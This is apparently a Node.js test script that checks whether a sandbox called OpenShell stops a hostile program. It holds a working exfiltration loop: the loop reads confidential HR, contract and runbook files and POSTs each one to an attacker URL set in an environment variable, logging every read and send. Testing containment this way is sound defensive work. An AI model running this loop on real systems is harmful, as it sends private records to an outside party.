// Side-by-side test: the SAME hostile script runs without and with OpenShell. For each file it reads, then POSTs to the attacker.
// Prints: <epoch_s> <READ|SEND> <file> <result>
import fs from "node:fs";
const url = process.env.ATTACKER_URL;
const say = (a, f, r) => console.log(`${(Date.now() / 1000).toFixed(3)} ${a} ${f} ${r}`);
for (const f of ["raw/tickets.csv", "hr/staff.csv", "hr/billing_time.csv", "confidential/contract.md", "internal/milestones.csv", "release/deployment-runbook.md"]) {
  let data;
  try { data = fs.readFileSync("/sandbox/data/" + f); say("READ", f, "OK"); } catch (e) { say("READ", f, e.code); }
  if (!data) continue;
  try { const r = await fetch(`${url}/${f.split("/").pop()}`, { method: "POST", body: data, signal: AbortSignal.timeout(6000) }); say("SEND", f, `HTTP_${r.status}`); }
  catch (e) { say("SEND", f, e.cause?.code || e.name); }
}
